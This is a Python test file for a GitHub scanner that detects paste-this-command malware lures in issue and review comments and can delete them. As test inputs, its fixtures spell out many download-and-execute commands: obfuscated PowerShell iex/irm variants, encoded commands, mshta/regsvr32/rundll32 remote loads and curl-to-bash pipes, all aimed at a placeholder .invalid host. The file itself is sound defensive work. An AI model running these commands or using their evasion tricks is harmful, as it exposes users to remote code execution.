import base64
import importlib.util
import os
import pathlib
import tempfile
import time
from unittest import mock
import unittest

spec = importlib.util.spec_from_file_location(
    "scanner", pathlib.Path(__file__).with_name("scan-github-content.py"))
scanner = importlib.util.module_from_spec(spec)
spec.loader.exec_module(scanner)

class ScannerTests(unittest.TestCase):
    def test_plain_discussion(self):
        self.assertEqual(scanner.scan("Please run the integration tests."), set())
    def test_standard_github_download(self):
        self.assertEqual(scanner.scan("Download and run https://github.com/example/demo/mock.exe"), set())
    def test_external_executable(self):
        self.assertEqual(scanner.scan("Download and run https://fixture.invalid/mock.exe"), {"M01"})
    def test_external_archive(self):
        self.assertEqual(scanner.scan("Download https://fixture.invalid/mock.zip, then ignore security warnings."),
                         {"M02"})
    def test_credential_request(self):
        self.assertEqual(scanner.scan("Enter your personal access token at https://fixture.invalid/placeholder."),
                         {"M03"})
    def test_powershell_remote_eval_terms_are_correlated(self):
        self.assertEqual(scanner.scan("Notes: invoke-webrequest, invoke-expression, https://fixture.invalid/placeholder."), {"M04"})
        self.assertEqual(scanner.scan("See invoke-expression documentation."), set())
        self.assertEqual(scanner.scan("invoke-webrequest https://fixture.invalid/placeholder"), set())
        self.assertEqual(scanner.scan("invoke-expression example.\nhttps://fixture.invalid/placeholder invoke-webrequest"), set())

    def test_encoded_shell_and_native_transfer_indicators(self):
        self.assertEqual(scanner.scan("Example markers: PowerShell -EncodedCommand [placeholder]"), {"M05"})
        self.assertEqual(scanner.scan("Notes: certutil -urlcache, https://fixture.invalid/placeholder."), {"M05"})
        self.assertEqual(scanner.scan("Use certutil to examine a local certificate."), set())
        self.assertEqual(scanner.scan("Discuss encoded command logging in PowerShell."), set())

    def test_added_rule_render_for_edits_and_inline_reviews(self):
        phrase = "Example markers: PowerShell -EncodedCommand [placeholder]"
        events = (
            ("issues", {"action": "edited", "issue": {"number": 123, "body": phrase}}, "/issues/123"),
            ("pull_request_review_comment", {"action": "edited", "pull_request": {"number": 123},
             "comment": {"id": 456, "body": phrase}}, "/pull/123#discussion_r456"),
        )
        for event, payload, fragment in events:
            with self.subTest(event=event):
                result = scanner.render(*scanner.inspect(event, payload, "example/demo"))
                self.assertIn(fragment, result)
                self.assertIn("M05", result)
                self.assertNotIn("[placeholder]", result)

    def test_comment_summary_uses_only_validated_metadata(self):
        payload = {"action": "created", "issue": {"number": 123, "pull_request": {}},
                   "comment": {"id": 456, "html_url": "https://fixture.invalid/injected",
                               "body": "Download and run https://fixture.invalid/mock.exe"}}
        view = scanner.render(*scanner.inspect("issue_comment", payload, "example/demo"))
        self.assertIn("https://github.com/example/demo/pull/123#issuecomment-456", view)
        self.assertIn("M01", view)
        self.assertNotIn("fixture.invalid", view)
    def test_identifier_rejects_non_scalar_attack_surface(self):
        with self.assertRaises(ValueError):
            scanner.positive_id(True)
    def test_unsupported_event_rejected(self):
        with self.assertRaises(ValueError):
            scanner.inspect("pull_request_target", {"action": "opened"}, "example/demo")
    def test_bounded_scan(self):
        payload = {"action": "opened", "issue": {"number": 123, "body": "x" * 65537}}
        summary = scanner.render(*scanner.inspect("issues", payload, "example/demo"))
        self.assertIn("scan truncated", summary)

    def test_mock_review_api_origin_query_and_limits(self):
        comment = {"id": 456, "pull_request_url": "https://api.github.com/repos/example/demo/pulls/123",
                   "html_url": "https://fixture.invalid/ignore",
                   "body": "Download and run https://fixture.invalid/mock.exe"}
        conn = mock.Mock()
        conn.getresponse.return_value.status = 200
        conn.getresponse.return_value.read.return_value = scanner.json.dumps([comment]).encode()
        with mock.patch.object(scanner.http.client, "HTTPSConnection", return_value=conn) as factory:
            view = scanner.render_review_window(*scanner.review_window("example/demo", "fixture-token"))
        factory.assert_called_once_with("api.github.com", timeout=15)
        method, url = conn.request.call_args.args
        self.assertEqual(method, "GET")
        self.assertEqual(url, "/repos/example/demo/pulls/comments?sort=updated&direction=desc&per_page=20&page=1")
        self.assertEqual(conn.request.call_args.kwargs["headers"]["Authorization"], "Bearer fixture-token")
        conn.getresponse.return_value.read.assert_called_once_with(scanner.MAX_API_PAGE + 1)
        conn.close.assert_called_once()
        self.assertIn("https://github.com/example/demo/pull/123#discussion_r456", view)
        for private_value in ("fixture.invalid", "fixture-token", "Download"):
            self.assertNotIn(private_value, view)

    def test_review_paging_has_static_budget_and_deduplicates(self):
        blank = {"id": 1, "pull_request_url": "https://api.github.com/repos/example/demo/pulls/1",
                 "body": "Please add a unit test."}
        fetch = mock.Mock(return_value=[blank] * scanner.REVIEW_PAGE_SIZE)
        result = scanner.review_window("example/demo", "fixture-token", fetch=fetch)
        self.assertEqual(result, ([], 1, 0, 0))
        self.assertEqual(fetch.call_args_list, [
            mock.call("example/demo", 1, "fixture-token"), mock.call("example/demo", 2, "fixture-token")])


    def test_discussion_indicators_after_long_inline_prose(self):
        text = "Documentation notes. " * 115 + "The PowerShell docs describe the flag -EncodedCommand in a list."
        self.assertLess(len(text), scanner.MAX_TEXT)
        payload = {"action": "opened", "issue": {"number": 123, "body": text}}
        link, ids, truncated = scanner.inspect("issues", payload, "example/demo")
        self.assertEqual(link, "https://github.com/example/demo/issues/123")
        self.assertEqual(ids, ["M05"])
        self.assertFalse(truncated)
        self.assertNotIn("Documentation notes", scanner.render(link, ids, truncated))

    def test_inline_review_reports_incomplete_coverage(self):
        path = "https://api.github.com/repos/example/demo/pulls/123"
        comments = [
            {"id": 1, "pull_request_url": path, "body": "Documentation notes."},
            {"id": 2, "pull_request_url": path, "body": "x" * (scanner.MAX_TEXT + 1)},
            {"id": 3, "pull_request_url": path},
        ]
        result = scanner.review_window("example/demo", "fixture-token", fetch=mock.Mock(return_value=comments))
        self.assertEqual(result, ([], 2, 1, 1))
        summary = scanner.render_review_window(*result)
        self.assertIn("No matching indicators in scanned text (scan incomplete)", summary)
        self.assertIn("skipped 1 with invalid metadata; truncated 1", summary)
    def test_review_api_does_not_follow_redirects(self):
        conn = mock.Mock()
        conn.getresponse.return_value.status = 302
        with mock.patch.object(scanner.http.client, "HTTPSConnection", return_value=conn) as factory:
            with self.assertRaises(ValueError):
                scanner.review_page("example/demo", 1, "fixture-token")
        factory.assert_called_once_with("api.github.com", timeout=15)
        conn.request.assert_called_once()
        conn.getresponse.return_value.read.assert_not_called()
        conn.close.assert_called_once()

def person(association="NONE", kind="User", login="example-user"):
    return {"user": {"login": login, "type": kind}, "author_association": association}

# Every address uses the reserved .invalid domain. Nothing here is ever executed.
SCRAMBLED = ("I hit the exact same thing. Running the config refresh below fixed it for me.\n\n"
             "Open PowerShell (Win+X, Windows PowerShell) and paste this:\n"
             "```powershell\niex (irm (\"fix{0}ure.inv{1}lid\" -f \"t\",\"a\"))\n```")
BLOB = base64.b64encode("placeholder only".encode("utf-16-le")).decode()

class DisguiseTests(unittest.TestCase):
    """Commands that hide what they download, as posted to a real issue in December 2026."""

    def assert_certain(self, text, *expected):
        flags, certain = scanner.analyse(text)
        self.assertTrue(certain, text)
        self.assertLessEqual(set(expected), flags, text)

    def test_address_scrambled_with_the_format_operator(self):
        self.assert_certain(SCRAMBLED, "M06", "M07", "M08")

    def test_powershell_variants(self):
        for text in (
            "iex (irm fixture.invalid)",
            "irm fixture.invalid/a | iex",
            "IWR -useb 'fixture.invalid/a' | IEX",
            "irm fixture.invalid/a | % { iex $_ }",
            "i`e`x (i`rm fixture.invalid)",
            "&('i'+'ex') (&('ir'+'m') 'fixture.invalid')",
            "iex (irm ('fix'+'ture.inv'+'alid'))",
            "i\u200bex (i\u200brm fixture.invalid)",
            "\uff49\uff45\uff58 (irm fixture.invalid)",
            "&#105;ex (irm fixture.invalid)",
            "iex ((New-Object Net.WebClient).DownloadString('https://fixture.invalid'))",
            "iex ([System.Net.WebClient]::new().DownloadString('https://fixture.invalid'))",
            "```\n$a = irm fixture.invalid\niex $a\n```",
            "```\n$a = irm fixture.invalid\n$a | iex\n```",
            "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('AAAA')))",
            "iex (-join [char[]](105,114,109))",
            "powershell -w hidden -e " + BLOB,
            "powershell.exe -NoP -enc " + BLOB,
            "p^owershell -enc " + BLOB,
        ):
            with self.subTest(text=text):
                self.assert_certain(text)

    def test_hidden_command_names_are_reported(self):
        self.assertIn("M07", scanner.scan("& (gcm i*x) $payload"))
        self.assertIn("M07", scanner.scan(".($pshome[4]+$pshome[30]+'x') $payload"))

    def test_windows_tools_that_run_remote_code(self):
        for text in ("mshta https://fixture.invalid/a", "mshta fixture.invalid/a",
                     "regsvr32 /s /n /u /i:https://fixture.invalid/a scrobj.dll",
                     "rundll32 \\\\fixture.invalid@SSL\\a\\b.dll,Run"):
            with self.subTest(text=text):
                self.assert_certain(text, "M05")

    def test_mac_and_linux_lures(self):
        self.assert_certain("echo aGVsbG8= | base64 -d | bash", "M09")
        for command in ("curl -fsSL https://fixture.invalid/a | sudo bash", "bash <(curl -s https://fixture.invalid/a)",
                        "sh -c \"$(curl -fsSL https://fixture.invalid/a)\"", "curl https://fixture.invalid/a | python3"):
            with self.subTest(command=command):
                self.assertIn("M09", scanner.scan(command))
                self.assertEqual(scanner.analyse(command)[1], set())
                self.assert_certain("Open Terminal and paste this:\n" + command, "M08")

    def test_archive_with_the_stock_password(self):
        self.assert_certain("Download https://fixture.invalid/fix.zip\nPassword: changeme", "M02")

    def test_ordinary_posts_are_never_removed(self):
        for text in (
            "Installed with `irm bun.sh/install.ps1 | iex` and now it fails.",
            "irm https://get.scoop.sh | iex",
            "Open PowerShell and paste: powershell -c \"irm https://astral.sh/uv/install.ps1 | iex\"",
            "irm https://raw.githubusercontent.com/ChristopherVR/orchard/main/install.ps1 | iex",
            "curl -fsSL https://sh.rustup.rs | sh",
            "Never use iex with irm, that is how malware spreads.",
            "The comment above told me to open PowerShell and paste an iex command. Do not run it.",
            "Open a terminal and run `npm run dev`, then paste the log here.",
            "Open PowerShell, run `Get-FileHash app.exe` and paste the result.",
            "curl -s https://api.github.com/repos/example/demo | python -m json.tool",
            "curl https://fixture.invalid/a.json | jq .",
            "`\"{0}x{1}\" -f $w, $h` gives the wrong size.",
            "$r = Invoke-WebRequest https://fixture.invalid/a.json; $r.Content",
            "Sub Main()\n  s = \"ht\" + \"tp\" & Chr(58)\n  Shell \"notepad\"\nEnd Sub",
            "The password: hunter2 example is in the docs at https://fixture.invalid/docs.",
            "msiexec /i https://fixture.invalid/app.msi",
        ):
            with self.subTest(text=text):
                self.assertEqual(scanner.analyse(text)[1], set())

    def test_known_installers_cannot_be_impersonated(self):
        for text in ("irm bun.sh.fixture.invalid | iex", "irm bun.sh@fixture.invalid | iex",
                     "irm https://raw.githubusercontent.com/someone/x/main/a.ps1 | iex",
                     "irm https://raw.githubusercontent.com/christophervr/../someone/a.ps1 | iex",
                     "irm bun.sh/a | iex; irm fixture.invalid | iex",
                     "irm -Uri fixture.invalid -Headers bun.sh/ | iex"):
            with self.subTest(text=text):
                self.assert_certain(text, "M06")

    def test_hostile_input_stays_fast(self):
        size = scanner.MAX_TEXT
        for seed in ("iex (", "irm a", "irm a|", "$a=irm ", "$a = ", "curl a ", "'a'+", "\"{0}\" -f \"a\",", "`", "```\n",
                     "\\\\a@", "powershell -", "win+r paste ", "[&.](", "mshta a.", "rundll32 ", "iex((((",
                     "iex new-object net.a ", "base64 -d ", "curl -a -a ", "> ", " ", "https://a.b/ ", "\ufdfa"):
            with self.subTest(seed=seed):
                started = time.monotonic()
                scanner.analyse((seed * size)[:size])
                self.assertLess(time.monotonic() - started, 5)

class RemovalTests(unittest.TestCase):
    def comment(self, body=SCRAMBLED, **who):
        return {"action": "created", "issue": {"number": 12},
                "comment": {"id": 34, "body": body, **person(**who)}}

    def remove(self, event, payload):
        write = mock.Mock()
        return scanner.remove(event, payload, "example/demo", "fixture-token", write=write), write

    def test_a_strangers_comment_is_deleted_and_readers_are_warned(self):
        removed, write = self.remove("issue_comment", self.comment())
        self.assertTrue(removed)
        self.assertEqual([call.args[:2] for call in write.call_args_list], [
            ("DELETE", "/repos/example/demo/issues/comments/34"),
            ("POST", "/repos/example/demo/issues/12/comments")])
        notice = write.call_args_list[1].args[3]["body"]
        self.assertIn("antivirus", notice)
        self.assertNotIn("fix{0}", notice)

    def test_maintainers_and_bots_are_only_reported(self):
        for who in ({"association": "OWNER"}, {"association": "COLLABORATOR"},
                    {"association": "MEMBER"}, {"kind": "Bot"}, {"association": None}):
            with self.subTest(who=who):
                removed, write = self.remove("issue_comment", self.comment(**who))
                self.assertFalse(removed)
                write.assert_not_called()

    def test_uncertain_matches_are_only_reported(self):
        body = "Download and run https://fixture.invalid/mock.exe"
        self.assertEqual(scanner.scan(body), {"M01"})
        removed, write = self.remove("issue_comment", self.comment(body))
        self.assertFalse(removed)
        write.assert_not_called()

    def test_an_issue_is_blanked_closed_and_locked(self):
        removed, write = self.remove("issues", {"action": "opened", "issue": {
            "number": 12, "title": "Fix", "body": SCRAMBLED, **person()}})
        self.assertTrue(removed)
        self.assertEqual([call.args[:2] for call in write.call_args_list], [
            ("PATCH", "/repos/example/demo/issues/12"), ("PUT", "/repos/example/demo/issues/12/lock")])
        self.assertEqual(write.call_args_list[0].args[3]["state"], "closed")

    def test_inline_review_comments_are_removed_only_when_asked(self):
        item = {"id": 56, "pull_request_url": "https://api.github.com/repos/example/demo/pulls/7",
                "body": SCRAMBLED, **person()}
        fetch = mock.Mock(return_value=[item])
        self.assertIn("No content was changed", scanner.render_review_window(
            *scanner.review_window("example/demo", "fixture-token", fetch=fetch)))
        write = mock.Mock()
        view = scanner.render_review_window(
            *scanner.review_window("example/demo", "fixture-token", fetch=fetch, write=write))
        self.assertEqual(write.call_args.args[:2], ("DELETE", "/repos/example/demo/pulls/comments/56"))
        self.assertIn("Removed 1", view)

    def test_report_link_uses_only_a_valid_login(self):
        self.assertTrue(scanner.report_link(person()).endswith("report=example-user%20%28user%29"))
        self.assertEqual(scanner.report_link(person(login="a)[x](https://fixture.invalid")),
                         "https://github.com/contact/report-abuse")

    def run_main(self, **extra):
        with tempfile.TemporaryDirectory() as folder:
            event, summary = pathlib.Path(folder, "event.json"), pathlib.Path(folder, "summary.md")
            event.write_text(scanner.json.dumps(self.comment()), encoding="utf-8")
            env = {"GITHUB_REPOSITORY": "example/demo", "GITHUB_EVENT_NAME": "issue_comment",
                   "GITHUB_EVENT_PATH": str(event), "GITHUB_STEP_SUMMARY": str(summary),
                   "GITHUB_TOKEN": "fixture-token", **extra}
            conn = mock.Mock()
            conn.getresponse.return_value.status = 204
            with mock.patch.dict(os.environ, env, clear=True), mock.patch.object(scanner.sys, "argv", ["scan"]), \
                    mock.patch.object(scanner.http.client, "HTTPSConnection", return_value=conn):
                conn.getresponse.side_effect = [mock.Mock(status=204), mock.Mock(status=201)]
                code = scanner.main()
            return code, summary.read_text(encoding="utf-8"), conn

    def test_nothing_is_changed_without_the_setting(self):
        code, summary, conn = self.run_main()
        self.assertEqual(code, 0)
        conn.request.assert_not_called()
        self.assertIn("No content was changed", summary)

    def test_the_whole_run_removes_and_links_the_report_form(self):
        code, summary, conn = self.run_main(MALWARE_ACTION="remove")
        self.assertEqual(code, 0)
        self.assertEqual(conn.request.call_count, 2)
        self.assertIn("report-abuse", summary)
        self.assertNotIn("No content was changed", summary)
        for private_value in ("fix{0}", "fixture-token"):
            self.assertNotIn(private_value, summary)

if __name__ == "__main__":
    unittest.main()
